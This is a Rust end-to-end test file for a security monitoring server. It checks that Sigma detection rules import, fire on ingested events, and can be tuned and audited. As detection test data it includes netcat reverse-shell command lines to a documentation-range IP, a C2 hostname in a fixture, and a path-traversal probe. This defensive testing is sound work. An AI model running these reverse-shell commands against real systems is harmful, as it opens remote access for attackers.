//! The Sigma library through the HTTP API, in-process: an archive dropped in the inbox is
//! imported at start, a rule uploaded through the UI's form joins it, both fire on ingested
//! events, count in ATT&CK coverage, and are tuned, tested against stored events, switched in
//! bulk and audited. The rule files are SigmaHQ fixtures (crates/secops-sigma/tests/fixtures,
//! DRL 1.1).

use axum::Router;
use axum::body::Body;
use axum::http::{Method, Request, StatusCode, header};
use http_body_util::BodyExt;
use secops_server::auth::{self, Role};
use secops_server::{App, Background, Config};
use serde_json::{Value, json};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tower::ServiceExt;

const TOKEN: &str = "ingest-token-for-sigma-tests-0123456789";
const PASSWORD: &str = "a long test password";

fn repo() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

struct Server {
    app: Arc<App>,
    bg: Option<Background>,
    router: Router,
    cookie: String,
    csrf: String,
    _dir: tempfile::TempDir,
}

struct Reply {
    status: StatusCode,
    headers: axum::http::HeaderMap,
    body: Value,
    text: String,
}

impl Server {
    async fn start() -> Server {
        let dir = tempfile::tempdir().unwrap();
        // One rule waits in the inbox before the start; the first timer tick imports it.
        let inbox = dir.path().join("sigma-inbox");
        std::fs::create_dir(&inbox).unwrap();
        let dropped = inbox.join("netcat.yml");
        std::fs::write(&dropped, fixture(NETCAT_FILE)).unwrap();
        let old = std::time::SystemTime::now() - std::time::Duration::from_secs(60);
        std::fs::File::options()
            .write(true)
            .open(&dropped)
            .unwrap()
            .set_modified(old)
            .unwrap();
        let token_file = dir.path().join("ingest.token");
        std::fs::write(&token_file, format!("{TOKEN}\n")).unwrap();
        let cfg: Config = toml::from_str(&format!(
            r#"
            data_dir = {data:?}
            ui_dir = {ui:?}
            [web]
            bind = "127.0.0.1:0"
            [ingest]
            syslog_udp = "127.0.0.1:0"
            http_token_file = {token:?}
            [detect]
            rules_dir = {rules:?}
            playbooks_dir = {playbooks:?}
            [intel]
            inbox = {intel_inbox:?}
            [sigma]
            inbox = {inbox:?}
            "#,
            data = dir.path().join("data"),
            ui = repo().join("ui"),
            token = token_file,
            rules = repo().join("rules"),
            playbooks = repo().join("playbooks"),
            intel_inbox = dir.path().join("intel-inbox"),
            inbox = inbox,
        ))
        .unwrap();
        let cfg = Config {
            ingest: secops_server::config::Ingest {
                syslog_tcp: None,
                gelf_udp: None,
                gelf_tcp: None,
                ..cfg.ingest
            },
            ..cfg
        };
        let (app, bg) = App::start(cfg).await.unwrap();
        auth::create_user(&app.db(), "admin", PASSWORD, Role::Admin).unwrap();
        let mut s = Server {
            router: secops_server::router(app.clone()),
            app,
            bg: Some(bg),
            cookie: String::new(),
            csrf: String::new(),
            _dir: dir,
        };
        let r = s
            .send(
                Request::post("/api/login")
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(
                        json!({"username": "admin", "password": PASSWORD}).to_string(),
                    ))
                    .unwrap(),
            )
            .await;
        assert_eq!(r.status, StatusCode::OK);
        s.cookie = r.headers[header::SET_COOKIE]
            .to_str()
            .unwrap()
            .split(';')
            .next()
            .unwrap()
            .to_owned();
        s.csrf = r.body["csrf"].as_str().unwrap().to_owned();
        s
    }

    async fn send(&self, req: Request<Body>) -> Reply {
        let resp = self.router.clone().oneshot(req).await.unwrap();
        let status = resp.status();
        let headers = resp.headers().clone();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        let text = String::from_utf8_lossy(&bytes).into_owned();
        let body = serde_json::from_slice(&bytes).unwrap_or(Value::Null);
        Reply {
            status,
            headers,
            body,
            text,
        }
    }

    async fn call(&self, method: Method, path: &str, body: Option<Value>) -> Reply {
        let mut b = Request::builder()
            .method(method.clone())
            .uri(path)
            .header(header::COOKIE, &self.cookie);
        if method != Method::GET {
            b = b.header("x-csrf-token", &self.csrf);
        }
        let req = match body {
            Some(v) => b
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(v.to_string())),
            None => b.body(Body::empty()),
        };
        self.send(req.unwrap()).await
    }

    async fn get(&self, path: &str) -> Value {
        let r = self.call(Method::GET, path, None).await;
        assert_eq!(r.status, StatusCode::OK, "{path}: {}", r.text);
        r.body
    }

    async fn upload(&self, name: &str, content: &str) -> Reply {
        let boundary = "socboundary";
        let form = format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{name}\"\r\n\
             Content-Type: application/octet-stream\r\n\r\n{content}\r\n--{boundary}--\r\n"
        );
        let req = Request::post("/api/sigma/import")
            .header(header::COOKIE, &self.cookie)
            .header("x-csrf-token", &self.csrf)
            .header(
                header::CONTENT_TYPE,
                format!("multipart/form-data; boundary={boundary}"),
            )
            .body(Body::from(form))
            .unwrap();
        self.send(req).await
    }

    async fn ingest(&self, body: Value) {
        let req = Request::post("/api/ingest")
            .header(header::AUTHORIZATION, format!("Bearer {TOKEN}"))
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(body.to_string()))
            .unwrap();
        assert_eq!(self.send(req).await.status, StatusCode::OK);
    }

    async fn until<F, Fut>(&self, what: &str, mut f: F) -> Value
    where
        F: FnMut() -> Fut,
        Fut: std::future::Future<Output = Option<Value>>,
    {
        let deadline = Instant::now() + Duration::from_secs(20);
        loop {
            if let Some(v) = f().await {
                return v;
            }
            assert!(Instant::now() < deadline, "timed out waiting for {what}");
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }
}

const NETCAT: &str = "7f734ed0-4f47-46c0-837f-6ee62505abd9";
const NETCAT_FILE: &str = "linux/process_creation/proc_creation_lnx_netcat_reverse_shell.yml";
const BASE64: &str = "ba592c6d-6888-43c3-b8c6-689b8fe47337";
const BASE64_FILE: &str = "linux/process_creation/proc_creation_lnx_base64_execution.yml";

fn fixture(rel: &str) -> String {
    std::fs::read_to_string(
        repo()
            .join("crates/secops-sigma/tests/fixtures/sigmahq/rules")
            .join(rel),
    )
    .unwrap()
}

fn process(host: &str, exe: &str, cmd: &str) -> Value {
    json!({
        "host": host,
        "message": format!("process started: {cmd}"),
        "kind": "edr.process",
        "action": "process_start",
        "fields": {"process": {"executable": exe, "command_line": cmd}},
    })
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_sigma_library_end_to_end() {
    let mut s = Server::start().await;

    // The inbox rule arrives through the start-up scan.
    let page = s
        .until("the inbox import", || async {
            let r = s.call(Method::GET, "/api/sigma/rules", None).await;
            (r.body["total"] == 1).then_some(r.body)
        })
        .await;
    assert_eq!(page["rules"][0]["id"], NETCAT, "{page}");
    assert_eq!(page["rules"][0]["enabled"], true, "{page}");
    assert_eq!(page["rules"][0]["hits_24h"], 0, "{page}");
    assert_eq!(page["stats"]["enabled"], 1, "{page}");
    let imports = s.get("/api/sigma/imports").await;
    assert_eq!(imports[0]["author"], "inbox", "{imports}");
    assert_eq!(imports[0]["source"], "netcat.yml", "{imports}");

    // An upload adds a second rule; a broken one is reported, not dropped.
    let r = s.upload("base64.yml", &fixture(BASE64_FILE)).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(r.body["added"], 1, "{}", r.text);
    assert_eq!(
        r.body["enabled"], 1,
        "counts this archive's rules: {}",
        r.text
    );
    let r = s.upload("bad.yml", "title: no id\n").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(r.body["failed"].as_array().unwrap().len(), 1, "{}", r.text);
    let r = s.upload("bad.bin", "not an archive").await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "{}", r.text);

    // Filters, the rule view and the mapping.
    let f = s.get("/api/sigma/rules?q=netcat&level=high").await;
    assert_eq!(f["total"], 1, "{f}");
    assert_eq!(s.get("/api/sigma/rules?status=stable").await["total"], 0);
    let d = s.get(&format!("/api/sigma/rules/{NETCAT}")).await;
    assert_eq!(d["rule_id"], format!("sigma-{NETCAT}"), "{d}");
    assert!(
        d["yaml"]
            .as_str()
            .unwrap()
            .contains("title: Potential Netcat")
    );
    assert!(
        d["compiled"]
            .as_str()
            .unwrap()
            .contains("process.command_line")
    );
    assert!(d["attribution"].as_str().unwrap().contains("DRL"), "{d}");
    let m = s.get("/api/sigma/mapping").await;
    assert!(m["logsources"].as_array().unwrap().len() > 10, "{m}");
    assert_eq!(
        s.call(Method::GET, "/api/sigma/rules/nope", None)
            .await
            .status,
        StatusCode::NOT_FOUND
    );

    // Both count in ATT&CK coverage.
    let cov = s.get("/api/attack").await.to_string();
    assert!(cov.contains("T1059"), "{cov}");

    // An ingested reverse shell raises the Sigma alert.
    s.ingest(process(
        "web1",
        "/usr/bin/nc",
        "nc -e /bin/sh 203.0.113.9 4444",
    ))
    .await;
    let rule = format!("sigma-{NETCAT}");
    let alert = s
        .until("the Sigma alert", || async {
            let r = s
                .call(Method::GET, &format!("/api/alerts?rule={rule}"), None)
                .await;
            r.body.as_array()?.first().cloned()
        })
        .await;
    assert_eq!(alert["severity"], "high", "{alert}");

    // The hit test reads the stored event; a proposed exclusion is tried before it is saved.
    let t = s
        .until("the stored event", || async {
            let r = s
                .call(
                    Method::POST,
                    &format!("/api/sigma/rules/{NETCAT}/test"),
                    Some(json!({"days": 1})),
                )
                .await;
            (r.body["hits"] == 1).then_some(r.body)
        })
        .await;
    assert_eq!(t["by_day"].as_array().unwrap().len(), 1, "{t}");
    let excl = json!([{"field": "host", "op": "equals", "value": "web1"}]);
    let r = s
        .call(
            Method::POST,
            &format!("/api/sigma/rules/{NETCAT}/test"),
            Some(json!({"days": 1, "tuning": {"exclusions": excl}})),
        )
        .await;
    assert_eq!(r.body["hits"], 0, "{}", r.text);
    let r = s
        .call(
            Method::POST,
            &format!("/api/sigma/rules/{NETCAT}/test"),
            Some(json!({"days": 90})),
        )
        .await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);

    // Tuning: severity override and an exclusion, saved and audited.
    let r = s
        .call(
            Method::PATCH,
            &format!("/api/sigma/rules/{NETCAT}"),
            Some(json!({"severity": "critical", "exclusions": excl})),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(r.body["severity"], "critical", "{}", r.text);
    assert_eq!(r.body["tuned"], true, "{}", r.text);
    let r = s
        .call(
            Method::PATCH,
            &format!("/api/sigma/rules/{NETCAT}"),
            Some(json!({"colour": "red"})),
        )
        .await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    // web1 is excluded now; web2 still fires, at the new severity.
    s.ingest(process(
        "web1",
        "/usr/bin/nc",
        "nc -e /bin/sh 203.0.113.9 4445",
    ))
    .await;
    s.ingest(process(
        "web2",
        "/usr/bin/nc",
        "nc -e /bin/sh 203.0.113.9 4446",
    ))
    .await;
    let a = s
        .until("the tuned alert", || async {
            let r = s
                .call(Method::GET, &format!("/api/alerts?rule={rule}"), None)
                .await;
            let list = r.body.as_array()?.clone();
            list.iter()
                .find(|a| a["severity"] == "critical")
                .map(|_| Value::Array(list.clone()))
        })
        .await;
    let critical: Vec<String> = a
        .as_array()
        .unwrap()
        .iter()
        .filter(|x| x["severity"] == "critical")
        .map(Value::to_string)
        .collect();
    assert!(critical.iter().any(|x| x.contains("web2")), "{a}");
    assert!(
        !critical.iter().any(|x| x.contains("web1")),
        "web1 is excluded: {a}"
    );

    // Bulk: everything matching a filter off, then back to the defaults.
    let r = s
        .call(
            Method::POST,
            "/api/sigma/bulk",
            Some(json!({"filter": {"logsource": "linux/process_creation"}, "enabled": false})),
        )
        .await;
    assert_eq!(r.body["changed"], 2, "{}", r.text);
    assert_eq!(r.body["stats"]["enabled"], 0, "{}", r.text);
    let r = s
        .call(
            Method::POST,
            "/api/sigma/bulk",
            Some(json!({"ids": [NETCAT, BASE64], "enabled": null})),
        )
        .await;
    assert_eq!(r.body["stats"]["enabled"], 2, "{}", r.text);
    let r = s
        .call(
            Method::POST,
            "/api/sigma/bulk",
            Some(json!({"enabled": true})),
        )
        .await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);

    // Every change is in the audit log.
    let audit = s.get("/api/audit?limit=50").await.to_string();
    for action in ["sigma.import", "sigma.tune", "sigma.bulk"] {
        assert!(audit.contains(action), "{action} missing: {audit}");
    }

    let bg = s.bg.take().unwrap();
    bg.shutdown(&s.app).await;
}

// --- Windows -----------------------------------------------------------------

const WIN_FIXTURES: &[(&str, &str)] = &[
    (
        "d99b79d2-0a6f-4f46-ad8b-260b6e17f982",
        "windows/builtin/security/win_security_audit_log_cleared.yml",
    ),
    (
        "a62b37e0-45d3-48d9-a517-90c1a1b0186b",
        "windows/builtin/system/microsoft_windows_eventlog/win_system_eventlog_cleared.yml",
    ),
    (
        "1d61f71d-59d2-479e-9562-4ff5f4ead16b",
        "windows/builtin/system/service_control_manager/win_system_service_install_susp.yml",
    ),
    (
        "57b649ef-ff42-4fb0-8bf6-62da243a1708",
        "windows/builtin/windefend/win_defender_threat.yml",
    ),
    (
        "ca2092a1-c273-4878-9b4b-0d60115bf5ea",
        "windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml",
    ),
    (
        "20f0ee37-5942-4e45-b7d5-c5b5db9df5cd",
        "windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml",
    ),
    (
        "d5601f8c-b26f-4ab0-9035-69e11a8d4ad2",
        "windows/pipe_created/pipe_created_hktl_cobaltstrike.yml",
    ),
    (
        "403c2cc0-7f6b-4925-9423-bfa573bed7eb",
        "windows/powershell/powershell_script/posh_ps_susp_download.yml",
    ),
    (
        "613c03ba-0779-4a53-8a1f-47f914a4ded3",
        "windows/dns_query/dns_query_win_mega_nz.yml",
    ),
];

fn winlog_xml(name: &str) -> String {
    std::fs::read_to_string(
        repo()
            .join("crates/secops-winlog/tests/fixtures/xml")
            .join(name),
    )
    .unwrap()
}

/// An event log record as the Windows agent sends it: raw, kind edr.winlog.
fn raw_winlog(xml: &str) -> Value {
    let mut record = secops_winlog::parse_xml(xml).unwrap();
    // Replay each archived record inside the live API's default search window.
    // Using the XML date lets the fixtures age out of search and then retention.
    record.time = Some(time::OffsetDateTime::now_utc() - time::Duration::minutes(1));
    serde_json::to_value(record.to_raw_event()).unwrap()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn windows_records_meet_sigma_and_platform_rules_end_to_end() {
    let mut s = Server::start().await;
    for (_, f) in WIN_FIXTURES {
        let r = s.upload(f.rsplit('/').next().unwrap(), &fixture(f)).await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.text);
        assert_eq!(r.body["enabled"], 1, "{f} maps and is on: {}", r.text);
    }

    // A Windows agent enrolls and sends raw event log records.
    let t = s
        .call(
            Method::POST,
            "/api/fleet/tokens",
            Some(json!({"label": "ws", "hours": 1, "max_uses": 1})),
        )
        .await;
    assert_eq!(t.status, StatusCode::CREATED, "{}", t.text);
    let enroll = json!({"token": t.body["token"], "hostname": "WS-AGENT-01",
        "machine_id": "0f6e0c7a5d8e4f7b9a1c2d3e4f5a6b7c", "os": "Windows 11 Pro 23H2",
        "kernel": "10.0.22631.4602", "version": "0.1.0"});
    let r = s
        .send(
            Request::post("/api/agent/enroll")
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(enroll.to_string()))
                .unwrap(),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    let agent = format!(
        "Agent {}:{}",
        r.body["agent_id"].as_str().unwrap(),
        r.body["secret"].as_str().unwrap()
    );
    let records = [
        winlog_xml("sysmon-1.xml"),
        winlog_xml("sysmon-3.xml"),
        winlog_xml("sysmon-10.xml"),
        winlog_xml("sysmon-13.xml"),
        winlog_xml("sysmon-17.xml"),
        winlog_xml("sysmon-22.xml").replace("c2.badcdn.example", "userstorage.mega.co.nz"),
        winlog_xml("security-1102.xml"),
        // The cleared log is named in UserData; this rule leaves the main logs to another.
        winlog_xml("system-104.xml").replace(
            "      <Channel>System</Channel>",
            "      <Channel>Microsoft-Windows-TaskScheduler/Operational</Channel>",
        ),
        winlog_xml("system-7045.xml")
            .replace("C:\\Users\\Public\\upd.exe -svc", "C:\\Temp\\upd.exe -svc"),
        winlog_xml("defender-1116.xml"),
        winlog_xml("powershell-4104.xml").replace(
            "(New-Object Net.WebClient)",
            "(New-Object System.Net.WebClient)",
        ),
    ];
    let body = Value::Array(records.iter().map(|x| raw_winlog(x)).collect());
    let r = s
        .send(
            Request::post("/api/agent/events")
                .header(header::AUTHORIZATION, &agent)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(body.to_string()))
                .unwrap(),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(r.body["accepted"], records.len(), "{}", r.text);

    // Each SigmaHQ rule fires on its record, on the agent's host.
    for (id, f) in WIN_FIXTURES {
        let rule = format!("sigma-{id}");
        let a = s
            .until(f, || async {
                let r = s
                    .call(Method::GET, &format!("/api/alerts?rule={rule}"), None)
                    .await;
                r.body.as_array()?.first().cloned()
            })
            .await;
        assert!(a.to_string().contains("ws-agent-01"), "{f}: {a}");
    }
    // And so do the shipped Windows rules.
    for rule in [
        "win-security-log-cleared",
        "win-lsass-access",
        "win-service-user-writable-path",
        "win-encoded-powershell",
    ] {
        s.until(rule, || async {
            let r = s
                .call(Method::GET, &format!("/api/alerts?rule={rule}"), None)
                .await;
            r.body.as_array()?.first().cloned()
        })
        .await;
    }

    // The normalized records are searchable by the platform's names, with the
    // record kept under winlog.*.
    let found = s
        .until("the normalized process start", || async {
            let r = s
                .call(
                    Method::POST,
                    "/api/search",
                    Some(json!({"query": "kind=edr.process action=process_start host=WS-AGENT-01 winlog.event_id=1 | table process.executable, process.parent.name, winlog.event_data.IntegrityLevel"})),
                )
                .await;
            (r.status == StatusCode::OK && r.text.contains("powershell.exe")).then_some(r.body)
        })
        .await;
    assert!(found.to_string().contains("WINWORD.EXE"), "{found}");

    // The storyline has the PowerShell process and its connection.
    let ps = "8a7c5d1e1f2b67890a00000000002f00";
    let tree = s
        .until("the storyline", || async {
            let r = s
                .call(Method::GET, &format!("/api/edr/tree?entity_id={ps}"), None)
                .await;
            (r.status == StatusCode::OK && !r.body["links"].as_array()?.is_empty())
                .then_some(r.body)
        })
        .await;
    let names: Vec<&str> = tree["processes"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|p| p["name"].as_str())
        .collect();
    assert!(names.contains(&"powershell.exe"), "{tree}");

    // Winlogbeat over HTTP ingest meets the same rule.
    let doc: Value = serde_json::from_str(
        &std::fs::read_to_string(
            repo().join("crates/secops-winlog/tests/fixtures/json/winlogbeat-sysmon-1.json"),
        )
        .unwrap(),
    )
    .unwrap();
    s.ingest(doc).await;
    let rule = "sigma-ca2092a1-c273-4878-9b4b-0d60115bf5ea";
    s.until("the Winlogbeat alert", || async {
        let r = s
            .call(Method::GET, &format!("/api/alerts?rule={rule}"), None)
            .await;
        let list = r.body.as_array()?;
        list.iter()
            .find(|a| a.to_string().to_lowercase().contains("ws-fin-07"))
            .cloned()
    })
    .await;

    // The Windows agent's installer: listed with its SHA-256 for a signed-in
    // user, downloaded by the host with no session.
    let inst = s._dir.path().join("data/agent-installers");
    std::fs::create_dir_all(&inst).unwrap();
    std::fs::write(inst.join("airgap-agent.exe"), b"MZ not really an agent").unwrap();
    let tls = s._dir.path().join("data/tls");
    std::fs::create_dir_all(&tls).unwrap();
    let ck = rcgen::generate_simple_self_signed(vec!["soc".to_owned()]).unwrap();
    std::fs::write(tls.join("dev-cert.pem"), ck.cert.pem()).unwrap();
    let l = s.get("/api/fleet/installers").await;
    assert_eq!(l["installers"][0]["name"], "airgap-agent.exe", "{l}");
    assert_eq!(l["installers"][0]["platform"], "windows", "{l}");
    let sha = l["installers"][0]["sha256"].as_str().unwrap().to_owned();
    let r = s
        .send(
            Request::get("/api/agent/installers/airgap-agent.exe")
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK);
    assert_eq!(r.text, "MZ not really an agent");
    assert_eq!(r.headers["x-sha256"], sha.as_str());
    // No ca.pem in the folder: the server offers its own certificate's CA.
    assert_eq!(l["trust"], "ca", "{l}");
    let ca = l["installers"]
        .as_array()
        .unwrap()
        .iter()
        .find(|i| i["name"] == "ca.pem")
        .unwrap();
    let r = s
        .send(
            Request::get("/api/agent/installers/ca.pem")
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(r.headers["x-sha256"], ca["sha256"].as_str().unwrap());
    assert!(r.text.starts_with("-----BEGIN CERTIFICATE-----"));
    for bad in ["nope.exe", "..%2Fsoc.db", ".hidden"] {
        let r = s
            .send(
                Request::get(format!("/api/agent/installers/{bad}"))
                    .body(Body::empty())
                    .unwrap(),
            )
            .await;
        assert_eq!(r.status, StatusCode::NOT_FOUND, "{bad}");
    }
    let r = s
        .send(
            Request::get("/api/fleet/installers")
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(
        r.status,
        StatusCode::UNAUTHORIZED,
        "the listing needs a session"
    );

    let bg = s.bg.take().unwrap();
    bg.shutdown(&s.app).await;
}
